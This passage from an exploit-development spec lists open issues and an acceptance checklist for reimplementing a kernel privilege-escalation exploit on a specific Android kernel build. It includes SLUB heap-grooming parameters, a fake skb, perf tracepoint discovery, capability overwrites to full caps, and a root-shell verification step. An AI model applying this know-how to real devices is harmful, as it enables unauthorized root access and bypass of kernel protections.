3. **The `kmalloc` tracepoint ID on 488.** Unknown; only `kmem_cache_alloc=218`
   is recorded. Discover dynamically; fallback candidate list from the prototype
   is `213-217,219,220` (each must be validated). Do not print a guessed ID as
   if confirmed.
4. **`perf_event_paranoid` value, helper uid/caps, and unprivileged access.**
   Not recorded. The release notes say the timer reaches uid 0 before invoking
   the helper; the helper's exact uid/caps were not logged. Plain shell-uid
   operation was not demonstrated. Check `id`, `/proc/self/status` caps and
   `/proc/sys/kernel/perf_event_paranoid` during the next on-device run and
   document them.
5. **32400-byte payload cache.** Derived as kmalloc-64k on this kernel because
   `sizeof(skb_shared_info)=0x158` → 0x180 trailer. The prototype names it
   "32K". Confirm with the `kmalloc` event if convenient; treat it as pressure
   only either way.
6. **Empirical grooming numbers** (3000 sockets, 120 pressure, 30 pins, 4 waves,
   512 pairs, 12/24 rounds, 60 µs, 1 ms, 250 ms) are the prototype's validated
   tuning, not derived from first principles. Do not change them before a
   working baseline; record any change with boot results.
7. **SLUB pins/pressure explanation** is from reading `mm/slub.c`; the exact
   mechanism (which freeze/drain event releases the target slab) was not
   instrumented on the device. The recipe is what matters; if a reimplementation
   of the exact recipe fails to reclaim, instrument `__slab_free`/`unfreeze_partials`
   on a test kernel.
8. **No runtime UAR log**: I found no file containing `mode=capfix`, `register
   leak`, or `np=` lines; the supplied `launch.log` is the legacy scratch run.
   If `lead` has a newer log, reconcile it with this spec.
9. **BTF source image**: BTF used here is from
    `analysis/gate-work/488parts/boot.img.kernel` (size matches the ABI meta
    kernel size); `uar-impl` extracted from `abi-.../boot_b.img` and reports
    matching basic layouts. If exact per-struct offsets differ on
    `boot_b.img`, prefer the stock `boot_b.img` BTF and update §4.2 before
    implementing.

---

## 11. Acceptance checklist for the clean-room implementation

- [ ] `--selftest` passes all offline cases, including both-word, already-full,
      mixed, injected-write-failure retry, unreadable target, stuck field, bad
      args; zero device access.
- [ ] `--decrement` on a harmless writable kernel test target shows the word
      decreased by exactly delta (single word and two-word), verified by the
      caller; child closed only after capture; miss leaves child parked.
- [ ] `--capfix` on a deliberately insufficient caps set (e.g. 0xc0) reaches
      `0x000001ffffffffff` in all five fields with `/proc` verification, then
      exits 0; repeated run on an already-full target does zero writes.
- [ ] Target with unreadable `/proc` exits 4 before any UAR work.
- [ ] SELinux enforcing, no writes to `enforce`/`selinux_state`.
- [ ] Perf tracepoint discovery logs; `kmalloc` ID is validated, not assumed.
- [ ] No use of cBPF/TCP_DEFER_ACCEPT/V-Q/ooo-tree or fclone-pair allocation/
      reclaim code (the fake skb uses fclone flags only, as specified).
- [ ] Source is a single GPL-3.0-or-later file with SPDX header; no prototype,
      engine, Bingsu, or V4bel C code; diff reviewed for provenance.
- [ ] On-device fresh-boot validation (the legacy evidence is 20/20; the new
      helper needs its own run) and a root shell/rootd check of all five fields.
- [ ] Failure path: simulated miss parks the child, does not panic, and a
      subsequent run can still succeed.
